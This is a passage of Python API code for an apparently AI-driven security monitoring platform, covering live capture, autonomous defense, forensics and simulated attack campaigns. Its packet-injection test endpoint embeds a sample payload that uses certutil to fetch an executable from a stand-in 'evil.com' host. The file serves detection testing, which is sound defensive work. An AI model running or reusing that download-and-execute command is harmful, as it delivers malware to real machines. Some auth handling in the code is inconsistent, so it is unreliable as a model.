        "suspicious": sum(1 for t in transfers if t["verdict"] == "suspicious"),
        "clean": sum(1 for t in transfers if t["verdict"] == "clean"),
        "transfers": transfers,
    }



#  Real-Time Live Capture Endpoints 

@network_router.post("/api/capture/start", summary="Start real-time packet capture from network interface")
async def capture_start(request: Request, interface: Optional[str] = None,
                       bpf_filter: Optional[str] = None):
    """Start live packet capture from a network interface.

    Captures real packets off the wire and feeds them through the AI pipeline
    for instant threat detection. This is what makes SOC with AI different from
    SIEM (log-based) and Wireshark (manual analysis).
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    from src.network.live_capture import live_capture
    result = live_capture.start_live_capture(interface, bpf_filter)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], detail=result)
    return result


@network_router.post("/api/capture/pcap", summary="Replay packets from a PCAP file")
async def capture_pcap(request: Request, body: Optional[CapturePcapRequest] = None, pcap_path: str = ""):
    """Replay packets from a .pcap file through the full AI pipeline."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    path = pcap_path or (body.pcap_path if body else "")
    if not path:
        return JSONResponse({"error": "pcap_path required"}, status_code=400)
    from src.network.live_capture import live_capture
    result = live_capture.start_pcap_capture(path)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], detail=result)
    return result


@network_router.post("/api/capture/demo", summary="Start demo packet capture (synthetic traffic)")
async def capture_demo(request: Request, count: int = 200, interval: float = 0.05):
    """Generate synthetic packets that flow through the full capture -> classify -> respond pipeline.

    Use this when live capture isn't available (no admin privileges, no Npcap, etc).
    Each packet is processed identically to a real packet: parsed, classified by the
    AI pipeline, and auto-responded to if it's a threat.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    count = InputValidator.validate_limit(count, default=200, max_val=5000)
    from src.network.live_capture import live_capture
    result = live_capture.start_demo_capture(count, interval)
    audit_logger.log(AuditAction.BATCH_IMPORTED, auth_ctx["user_id"],
                     username=auth_ctx["username"],
                     detail={"action": "demo_capture", "count": count})
    return result


@network_router.post("/api/capture/stop", summary="Stop packet capture")
async def capture_stop(request: Request):
    """Stop any running packet capture (live, PCAP, or demo)."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    from src.network.live_capture import live_capture
    result = live_capture.stop()
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"], detail=result)
    return result


@network_router.get("/api/capture/status", summary="Packet capture status and stats")
async def capture_status(request: Request):
    """Get current capture mode, packet count, threat count, and throughput."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.live_capture import live_capture
    return live_capture.get_capture_status()


@network_router.get("/api/capture/feed", summary="Get captured packets (live feed)")
async def capture_feed(request: Request, limit: int = 50, threats_only: bool = False):
    """Get recent captured packets with full metadata and AI classification."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    limit = InputValidator.validate_limit(limit, default=50, max_val=500)
    from src.network.live_capture import live_capture
    return {"packets": live_capture.get_live_feed(limit, threats_only)}


@network_router.get("/api/capture/packet/{packet_id}", summary="Get full packet details")
async def capture_packet_detail(request: Request, packet_id: int):
    """Get complete details for a specific captured packet."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.live_capture import live_capture
    detail = live_capture.get_packet_detail(packet_id)
    if not detail:
        return JSONResponse({"error": "Packet not found"}, status_code=404)
    return detail



#  Rate Limiting Endpoints 

@network_router.get("/api/capture/rate-limit", summary="Get current rate limit configuration and stats")
async def rate_limit_status(request: Request):
    """View current rate limiting config and packet drop statistics."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.rate_limiter import capture_rate_limiter
    return {
        "config": capture_rate_limiter.config.to_dict(),
        "stats": capture_rate_limiter.stats.to_dict(),
    }


@network_router.post("/api/capture/rate-limit", summary="Update rate limit configuration")
async def rate_limit_update(request: Request, max_pps: int = 0, max_bandwidth_mbps: float = 0,
                           burst_allowance: int = 50, sample_rate: int = 1, adaptive: bool = False):
    """Configure packet capture rate limits to prevent network congestion.

    Args:
        max_pps: Max packets per second (0 = unlimited)
        max_bandwidth_mbps: Max bandwidth in megabits per second (0 = unlimited)
        burst_allowance: How many packets above PPS limit allowed in bursts
        sample_rate: When rate-limited, keep every Nth packet (1 = keep all)
        adaptive: Auto-throttle based on CPU usage
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    from src.network.rate_limiter import capture_rate_limiter
    max_bps = int(max_bandwidth_mbps * 1024 * 1024 / 8) if max_bandwidth_mbps > 0 else 0
    updated = capture_rate_limiter.update_config(
        max_pps=max_pps,
        max_bandwidth_bps=max_bps,
        burst_allowance=burst_allowance,
        sample_rate=max(sample_rate, 1),
        adaptive=adaptive,
    )
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"],
                     detail={"rate_limit_config": updated})
    return {"status": "updated", "config": updated}


@network_router.post("/api/capture/rate-limit/reset", summary="Reset rate limit statistics")
async def rate_limit_reset(request: Request):
    """Reset all rate limiter drop counters and windows."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.rate_limiter import capture_rate_limiter
    capture_rate_limiter.reset()
    return {"status": "reset"}


@network_router.get("/api/capture/rate-limit/presets", summary="List rate limit preset configurations")
async def rate_limit_presets(request: Request):
    """Get predefined rate limit configurations."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    from src.network.rate_limiter import (
        preset_conservative, preset_balanced, preset_aggressive, preset_unlimited
    )
    return {
        "presets": {
            "conservative": preset_conservative().to_dict(),
            "balanced": preset_balanced().to_dict(),
            "aggressive": preset_aggressive().to_dict(),
            "unlimited": preset_unlimited().to_dict(),
        }
    }


@network_router.post("/api/capture/rate-limit/preset", summary="Apply a rate limit preset")
async def rate_limit_apply_preset(request: Request, preset: str = "balanced"):
    """Apply a predefined rate limit preset (conservative, balanced, aggressive, unlimited)."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    from src.network.rate_limiter import (
        capture_rate_limiter, preset_conservative, preset_balanced,
        preset_aggressive, preset_unlimited,
    )
    presets = {
        "conservative": preset_conservative,
        "balanced": preset_balanced,
        "aggressive": preset_aggressive,
        "unlimited": preset_unlimited,
    }
    if preset not in presets:
        return JSONResponse({"error": f"Unknown preset: {preset}. Use: {list(presets.keys())}"},
                            status_code=400)
    config = presets[preset]()
    capture_rate_limiter.update_config(
        max_pps=config.max_pps,
        max_bandwidth_bps=config.max_bandwidth_bps,
        burst_allowance=config.burst_allowance,
        sample_rate=config.sample_rate,
    )
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx["user_id"],
                     detail={"preset_applied": preset})
    return {"status": "applied", "preset": preset, "config": config.to_dict()}



#  Network Response History 

@network_router.get("/api/network/responses", summary="Response action history")
async def response_history(request: Request, limit: int = 50):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"events": response_engine.get_response_events(limit)}


@network_router.post("/api/network/rollback/{event_id}", summary="Rollback a response action")
async def rollback_response(event_id: str, request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or not auth_manager.has_permission(auth_ctx, "configure"):
        return JSONResponse({"error": "Forbidden"}, status_code=403)
    return response_engine.rollback_action(event_id)


@network_router.get("/api/network/classify", summary="Classify a sample packet")
async def classify_packet(request: Request, src_ip: str = "10.0.1.1", dst_ip: str = "10.0.1.2",
                          src_port: int = 49152, dst_port: int = 443, protocol: str = "HTTPS"):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    event = packet_engine.process_packet(src_ip, dst_ip, src_port, dst_port, protocol, 100)
    return {
        "classification": event.classification,
        "confidence": event.confidence,
        "threat_type": event.threat_type,
        "is_suspicious": event.is_suspicious,
    }



#  Self-Defense Loop Endpoints 

@network_router.post("/api/defense/start", summary="Start autonomous self-defense loop")
async def defense_start(request: Request, mode: str = "active", interval: float = 1.0):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    self_defense.set_mode(mode)
    result = self_defense.start(interval)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx.user_id, result)
    return result


@network_router.post("/api/defense/stop", summary="Stop self-defense loop")
async def defense_stop(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    result = self_defense.stop()
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx.user_id, result)
    return result


@network_router.get("/api/defense/status", summary="Self-defense loop status")
async def defense_status(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return self_defense.get_status()


@network_router.post("/api/defense/mode", summary="Set defense mode")
async def defense_mode(request: Request, body: DefenseModeRequest, mode: str = "active"):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin",):
        return JSONResponse({"error": "Admin only"}, status_code=403)
    result = self_defense.set_mode(mode)
    audit_logger.log(AuditAction.SIEM_CONFIG_CHANGED, auth_ctx.user_id, result)
    return result


@network_router.post("/api/defense/inject-threat", summary="Inject test threat for demo")
async def inject_threat(request: Request, src_ip: str = "185.220.101.1",
                        dst_ip: str = "10.0.1.5", threat_type: str = "malware",
                        classification: str = "malware", confidence: float = 0.9):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    result = self_defense.inject_threat(src_ip, dst_ip, threat_type, classification, confidence)
    # Record in heatmap and forensics
    if result.get("event"):
        threat_heatmap.record_event(result["event"])
        network_forensics.record_packet(result["event"])
    return result


@network_router.get("/api/defense/trends", summary="Threat trend history")
async def defense_trends(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"trends": self_defense.get_threat_trends()}


@network_router.get("/api/defense/events", summary="Recent defense action events")
async def defense_events(request: Request, limit: int = 50):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"events": self_defense.get_defense_events(limit)}



#  Threat Heatmap Endpoints 

@network_router.get("/api/heatmap/points", summary="Geographic threat map points")
async def heatmap_points(request: Request, limit: int = 500, suspicious_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"points": threat_heatmap.get_geo_points(limit, suspicious_only)}


@network_router.get("/api/heatmap/attacks", summary="Attack connection lines for map")
async def heatmap_attacks(request: Request, limit: int = 100):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"attacks": threat_heatmap.get_attack_lines(limit)}


@network_router.get("/api/heatmap/temporal", summary="Temporal threat heatmap grid")
async def heatmap_temporal(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"grid": threat_heatmap.get_temporal_heatmap()}


@network_router.get("/api/heatmap/clusters", summary="Geographic threat clusters")
async def heatmap_clusters(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"clusters": threat_heatmap.get_geo_clusters()}


@network_router.get("/api/heatmap/summary", summary="Heatmap summary statistics")
async def heatmap_summary(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return threat_heatmap.get_summary()


@network_router.post("/api/heatmap/generate-demo", summary="Generate demo attack data for the threat map")
async def heatmap_generate_demo(request: Request, count: int = 30):
    """Generate diverse international demo attack data so the SVG threat map
    shows animated attack lines between multiple countries.
    
    Call this after starting the watchdog in demo mode to populate the map
    with realistic global threat visualization.
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    generated = threat_heatmap.generate_demo_attacks(min(count, 100))
    summary = threat_heatmap.get_summary()
    return {
        "generated": generated,
        "total_events": summary["total_events"],
        "suspicious_events": summary["suspicious_events"],
        "unique_countries": summary["unique_source_countries"],
        "threat_rate": summary["threat_rate"],
    }


@network_router.get("/api/heatmap/timeline", summary="Live event timeline")
async def heatmap_timeline(request: Request, limit: int = 100):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"timeline": threat_heatmap.get_timeline(limit)}



#  Network Forensics Endpoints 

@network_router.get("/api/forensics/traces", summary="Forensic connection traces")
async def forensics_traces(request: Request, limit: int = 50, suspicious_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"traces": network_forensics.get_traces(limit, suspicious_only)}


@network_router.get("/api/forensics/trace/{trace_id}", summary="Get specific forensic trace")
async def forensics_trace_detail(request: Request, trace_id: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    trace = network_forensics.get_trace(trace_id)
    if not trace:
        return JSONResponse({"error": "Trace not found"}, status_code=404)
    return trace


@network_router.get("/api/forensics/timeline", summary="Full forensic timeline")
async def forensics_timeline(request: Request, limit: int = 200, suspicious_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"timeline": network_forensics.get_timeline(limit, suspicious_only)}


@network_router.get("/api/forensics/anomalies", summary="Detected anomaly windows")
async def forensics_anomalies(request: Request, limit: int = 50):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"anomalies": network_forensics.get_anomalies(limit)}


@network_router.get("/api/forensics/report/{trace_id}", summary="Markdown forensic report")
async def forensics_report(request: Request, trace_id: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    report = network_forensics.get_forensic_report(trace_id)
    if not report:
        return JSONResponse({"error": "Report not found"}, status_code=404)
    return HTMLResponse(content=report, media_type="text/markdown")


@network_router.post("/api/forensics/export/{trace_id}", summary="Export forensic evidence")
async def forensics_export(request: Request, trace_id: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx or auth_ctx["role"].value not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)
    evidence = network_forensics.export_evidence(trace_id)
    if not evidence:
        return JSONResponse({"error": "Evidence not found"}, status_code=404)
    audit_logger.log(AuditAction.DATA_EXPORT, auth_ctx.user_id, {"trace_id": trace_id})
    return evidence


@network_router.get("/api/forensics/stats", summary="Forensics engine statistics")
async def forensics_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return network_forensics.get_stats()


@network_router.get("/api/network/overview", summary="Comprehensive network status")
async def network_overview(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return self_defense.get_network_overview()



#  Self-Defending Pipeline Endpoints 

@network_router.get("/api/pipeline/stats", summary="Attack pipeline statistics")
async def pipeline_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return attack_pipeline.get_stats()


@network_router.get("/api/pipeline/events", summary="Recent pipeline events")
async def pipeline_events(request: Request, limit: int = 50, suspicious_only: bool = False):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    limit = InputValidator.validate_limit(limit, default=50, max_val=500)
    return {"events": attack_pipeline.get_events(limit, suspicious_only)}


@network_router.get("/api/pipeline/blocked", summary="List blocked IPs")
async def pipeline_blocked(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"blocked": attack_pipeline.get_blocked_ips()}


@network_router.get("/api/pipeline/threats", summary="Threat summary by type and source")
async def pipeline_threats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return attack_pipeline.get_threat_summary()


@network_router.get("/api/pipeline/responses", summary="Response action log")
async def pipeline_responses(request: Request, limit: int = 50):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"responses": attack_pipeline.get_response_log(limit)}


@network_router.post("/api/pipeline/inject", summary="Inject packets into the pipeline")
async def pipeline_inject(request: Request, src_ip: str = "185.220.101.1",
                          dst_ip: str = "10.0.1.5", dst_port: int = 443,
                          protocol: str = "TCP", length: int = 1500):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    import re as _re
    ip_re = _re.compile(r'^(\d{1,3}\.){3}\d{1,3}$')
    if not ip_re.match(src_ip) or not ip_re.match(dst_ip):
        return JSONResponse({"error": "Invalid IP address"}, status_code=400)
    # Generate malicious payload for suspicious IPs
    payload = b""
    if src_ip in ("185.220.101.1", "203.0.113.45"):
        payload = b"POST /cmd HTTP/1.1\r\nHost: c2.evil.com\r\n\r\ncertutil.exe -urlcache -split -f http://evil.com/mal.exe"
    event = attack_pipeline.process_packet(
        src_ip=src_ip, dst_ip=dst_ip,
        src_port=random.randint(40000, 65535), dst_port=dst_port,
        protocol=protocol, length=length, payload=payload,
    )
    # Feed into heatmap + forensics
    threat_heatmap.record_event(event.to_dict())
    network_forensics.record_packet(event.to_dict())
    return event.to_dict()


@network_router.post("/api/simulator/run", summary="Run a realistic attack campaign")
async def simulator_run(request: Request, attack_type: str = "apt"):
    """Run a multi-stage attack campaign through the full pipeline.
    Each stage generates packets that flow through:
    capture -> DPI -> AI classify -> auto-respond -> forensic log
    """
    auth_ctx = auth_manager.authenticate_request(request)
    role_val = getattr(auth_ctx["role"], 'value', auth_ctx["role"])
    if role_val not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)

    valid_types = {"apt", "ransomware", "brute_force", "port_scan", "ddos"}
    if attack_type not in valid_types:
        return JSONResponse({"error": f"Invalid type. Use: {', '.join(valid_types)}"}, status_code=400)

    campaign = attack_simulator.generate_campaign(attack_type)
    campaign.start_time = time.time()

    # Run all packets through the pipeline
    all_events = []
    for stage in campaign.stages:
        stage_events = []
        for pkt in stage.packets:
            event = attack_pipeline.process_packet(
                src_ip=pkt["src_ip"], dst_ip=pkt["dst_ip"],
                src_port=pkt["src_port"], dst_port=pkt["dst_port"],
                protocol=pkt["protocol"], length=pkt["length"],
                payload=pkt.get("payload", b""),
            )
            stage_events.append(event)
            # Feed into heatmap + forensics
            threat_heatmap.record_event(event.to_dict())
            network_forensics.record_packet(event.to_dict())

            if event.threat_category != "normal":
                campaign.threats_detected += 1
            campaign.responses_triggered += len(event.response_actions)
            for action in event.response_actions:
                if "block" in action and event.src_ip not in campaign.ips_blocked:
                    campaign.ips_blocked.append(event.src_ip)

        all_events.extend(stage_events)

    campaign.end_time = time.time()

    # Audit log
    audit_logger.log(
        AuditAction.SYSTEM_START,
        detail={"attack_campaign": attack_type, "stages": len(campaign.stages),
                 "packets": campaign.total_packets, "threats": campaign.threats_detected},
    )

    return {
        "campaign": campaign.to_dict(),
        "pipeline_stats": attack_pipeline.get_stats(),
        "blocked_ips": attack_pipeline.get_blocked_ips(),
        "threat_summary": attack_pipeline.get_threat_summary(),
    }


@network_router.get("/api/simulator/scenarios", summary="List available attack scenarios")
async def simulator_scenarios(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"scenarios": attack_simulator.list_scenarios()}


@network_router.get("/api/simulator/overview", summary="Full self-defense overview")
async def simulator_overview(request: Request):
    """Get comprehensive status of the entire self-defending SOC."""
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {
        "pipeline": attack_pipeline.get_stats(),
        "defense": self_defense.get_status(),
        "blocked_ips": attack_pipeline.get_blocked_ips(),
        "threats": attack_pipeline.get_threat_summary(),
        "recent_events": attack_pipeline.get_events(10, True),
        "recent_responses": attack_pipeline.get_response_log(10),
    }


#  Attack Simulation Endpoints

class SimulationRequest(BaseModel):
    scenario: str = Field("apt", pattern=r'^(apt|ransomware|brute_force|port_scan|ddos|insider|supply_chain)$')
    num_alerts: int = Field(50, ge=1, le=10000)


@network_router.post("/api/simulation/run", summary="Run a simulated attack scenario")
async def run_simulation(body: SimulationRequest, request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)

    import random
    scenarios = {
        "apt": {
            "name": "Advanced Persistent Threat",
            "description": "Multi-stage attack with lateral movement, credential theft, and data exfiltration",
            "stages": [
                {"event": "Initial access via phishing email", "severity": "medium", "category": "initial_access", "source_ip": "185.220.101.1", "technique": "T1566"},
                {"event": "PowerShell execution on workstation", "severity": "medium", "category": "execution", "source_ip": "10.0.4.18", "technique": "T1059.001"},
                {"event": "Credential dumping with Mimikatz", "severity": "critical", "category": "credential_access", "source_ip": "10.0.4.18", "technique": "T1003.001"},
                {"event": "Lateral movement to DC-01 via RDP", "severity": "critical", "category": "lateral_movement", "source_ip": "10.0.4.18", "technique": "T1021.001"},
                {"event": "Data exfiltration to external C2", "severity": "critical", "category": "data_exfiltration", "source_ip": "10.0.4.18", "technique": "T1048"},
            ],
        },
        "ransomware": {
            "name": "Ransomware Attack",
            "description": "Encryption-based attack targeting critical assets",
            "stages": [
                {"event": "Ransomware payload delivered via email", "severity": "high", "category": "malware", "source_ip": "203.0.113.45", "technique": "T1566.001"},
                {"event": "File encryption initiated on WS-PROD-03", "severity": "critical", "category": "ransomware", "source_ip": "10.0.5.32", "technique": "T1486"},
                {"event": "Shadow copies deleted", "severity": "critical", "category": "impact", "source_ip": "10.0.5.32", "technique": "T1490"},
                {"event": "Ransom note deployed", "severity": "critical", "category": "impact", "source_ip": "10.0.5.32", "technique": "T1489"},
            ],
        },
        "brute_force": {
            "name": "Brute Force Attack",
            "description": "Credential guessing against VPN and admin accounts",
            "stages": [
                {"event": "VPN login attempts from foreign IP", "severity": "high", "category": "brute_force", "source_ip": "185.220.101.2", "technique": "T1110"},
                {"event": "Successful VPN login with compromised creds", "severity": "critical", "category": "initial_access", "source_ip": "185.220.101.2", "technique": "T1078"},
                {"event": "Admin account enumeration", "severity": "high", "category": "discovery", "source_ip": "185.220.101.2", "technique": "T1087"},
                {"event": "Privilege escalation to domain admin", "severity": "critical", "category": "privilege_escalation", "source_ip": "185.220.101.2", "technique": "T1068"},
            ],
        },
    }

    scenario = scenarios.get(body.scenario, scenarios["apt"])
    alerts_generated = []

    for stage in scenario["stages"]:
        for _ in range(body.num_alerts // len(scenario["stages"])):
            alert = {
                "title": f"[{stage['severity'].upper()}] {stage['event']}",
                "description": f"Simulated {scenario['name']} - {stage['event']}. Source: {stage['source_ip']}. MITRE: {stage['technique']}",
                "source": random.choice(["siem", "edr", "ndr", "ids"]),
                "severity": stage["severity"],
                "category": stage["category"],
                "source_ip": stage["source_ip"],
                "mitre_technique": stage["technique"],
                "confidence": random.uniform(0.7, 0.99),
                "timestamp": time.time() - random.randint(0, 3600),
            }
            alerts_generated.append(alert)

    # Triage the simulated alerts
    alert_objects = []
    for a in alerts_generated:
        try:
            alert_obj = Alert(
                title=a["title"],
                description=a["description"],
                source=a["source"],
                severity=a["severity"],
                category=a["category"],
            )
            _latest_alerts[alert_obj.id] = alert_obj
            alert_objects.append(alert_obj)
        except (ValueError, KeyError, TypeError) as exc:
            logger.warning(f"Failed to create alert object: {exc}")

    if alert_objects:
        summary = aggregator.triage_summary(alert_objects)
        _latest_results["results"] = summary["results"]
        _latest_results["summary"] = {
            "total": summary["total_alerts_received"],
            "kept": summary["after_filtering"],
            "suppressed": summary["suppressed"],
            "groups": summary["correlated_groups"],
            "actions": summary["action_distribution"],
        }

    audit_logger.log(
        AuditAction.BATCH_IMPORTED,
        user_id=auth_ctx["user_id"],
        username=auth_ctx["username"],
        detail={"scenario": body.scenario, "alerts_generated": len(alerts_generated)},
        resource_type="simulation",
    )

    return {
        "status": "ok",
        "scenario": scenario["name"],
        "description": scenario["description"],
        "alerts_generated": len(alerts_generated),
        "stages": len(scenario["stages"]),
        "triage_results": {
            "total": summary["total_alerts_received"] if alert_objects else 0,
            "kept": summary["after_filtering"] if alert_objects else 0,
            "suppressed": summary["suppressed"] if alert_objects else 0,
        },
    }


@network_router.get("/api/simulation/scenarios", summary="List available attack scenarios")
async def list_scenarios(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {
        "scenarios": [
            {"id": "apt", "name": "Advanced Persistent Threat", "description": "Multi-stage attack with lateral movement and data exfiltration", "stages": 5},
            {"id": "ransomware", "name": "Ransomware Attack", "description": "Encryption-based attack targeting critical assets", "stages": 4},
            {"id": "brute_force", "name": "Brute Force Attack", "description": "Credential guessing against VPN and admin accounts", "stages": 4},
        ]
    }



#  Network Behavior Analysis Endpoints 

@network_router.post("/api/behavior/observe", summary="Observe a connection for behavioral analysis")
async def behavior_observe(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    body = await request.json()
    signals = behavior_analyzer.observe_connection(
        src_ip=body.get("src_ip", "10.0.1.1"),
        dst_ip=body.get("dst_ip", "10.0.1.2"),
        dst_port=body.get("dst_port", 80),
        protocol=body.get("protocol", "TCP"),
        bytes_sent=body.get("bytes_sent", 0),
        bytes_recv=body.get("bytes_recv", 0),
    )
    return {"signals": [s.to_dict() for s in signals]}


@network_router.get("/api/behavior/signals", summary="Get behavioral signals")
async def behavior_signals(request: Request, limit: int = 50, severity: str = None):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    limit = InputValidator.validate_limit(limit, default=50, max_val=500)
    return {"signals": behavior_analyzer.get_all_signals(limit, severity)}


@network_router.get("/api/behavior/profile/{ip}", summary="Get IP behavior profile")
async def behavior_profile(request: Request, ip: str):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    profile = behavior_analyzer.get_ip_profile(ip)
    if not profile:
        return JSONResponse({"error": "IP not found"}, status_code=404)
    return profile


@network_router.get("/api/behavior/top-offenders", summary="IPs with most behavioral signals")
async def behavior_top_offenders(request: Request, limit: int = 10):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return {"offenders": behavior_analyzer.get_top_offenders(limit)}


@network_router.get("/api/behavior/stats", summary="Behavior analyzer statistics")
async def behavior_stats(request: Request):
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    return behavior_analyzer.get_stats()



#  Full Pipeline End-to-End Test 

@network_router.post("/api/pipeline/e2e-test", summary="Run end-to-end pipeline test with all layers")
async def pipeline_e2e_test(request: Request):
    """Run a complete end-to-end test exercising all architecture layers:
    1. Packet Capture Layer (log parser)
    2. AI Detection Layer (pipeline + phishing + behavior)
    3. Alert & Response Layer (auto-respond + heatmap + forensics)
    4. SOC Integration (triage + feedback)
    """
    auth_ctx = auth_manager.authenticate_request(request)
    if not auth_ctx:
        return JSONResponse({"error": "Not authenticated"}, status_code=401)
    role_val = getattr(auth_ctx["role"], "value", auth_ctx["role"])
    if role_val not in ("admin", "analyst"):
        return JSONResponse({"error": "Insufficient permissions"}, status_code=403)

